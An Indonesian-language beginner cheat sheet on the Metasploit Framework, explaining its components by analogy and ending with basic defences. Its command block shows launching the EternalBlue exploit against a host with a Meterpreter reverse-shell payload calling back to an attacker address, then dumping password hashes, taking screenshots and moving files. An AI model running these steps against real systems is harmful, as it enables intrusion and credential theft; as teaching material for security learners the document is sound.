# 🔨 Metasploit Framework

## Apa itu?
Bengkel lengkap montir keamanan — semua alat exploit ada di satu tempat.

## Analogi
Metasploit = **bengkel mobil terlengkap**. Ada kunci pas, obeng, mesin bubut — semua ada. Tinggal pilih alat yang cocok!

## Komponen

| Komponen | Fungsi |
|----------|--------|
| **Exploit** | Cara masuk ke target |
| **Payload** | Apa yang dilakukan setelah masuk |
| **Auxiliary** | Scanner, fuzzers, tools |
| **Post** | Setelah masuk — escalate, dump |
| **Meterpreter** | Shell super (file, keylogger, screenshot) |

## Perintah Dasar

```bash
# Buka Metasploit
msfconsole

# Cari exploit
search eternalblue

# Pakai exploit
use exploit/windows/smb/ms17_010_eternalblue

# Cek option
show options

# Set parameter
set RHOSTS 192.168.1.100
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.1.50

# Jalankan
exploit

# Di Meterpreter:
sysinfo          # info sistem
getuid           # user saat ini
hashdump         # dump password hash
screenshot       # screenshot layar
upload file.txt  # upload file
download file.txt # download file
shell            # ke system shell
```

## Pertahanan
- ✅ Patch management (selalu update!)
- ✅ Antivirus/EDR
- ✅ Network segmentation
- ✅ Application whitelisting
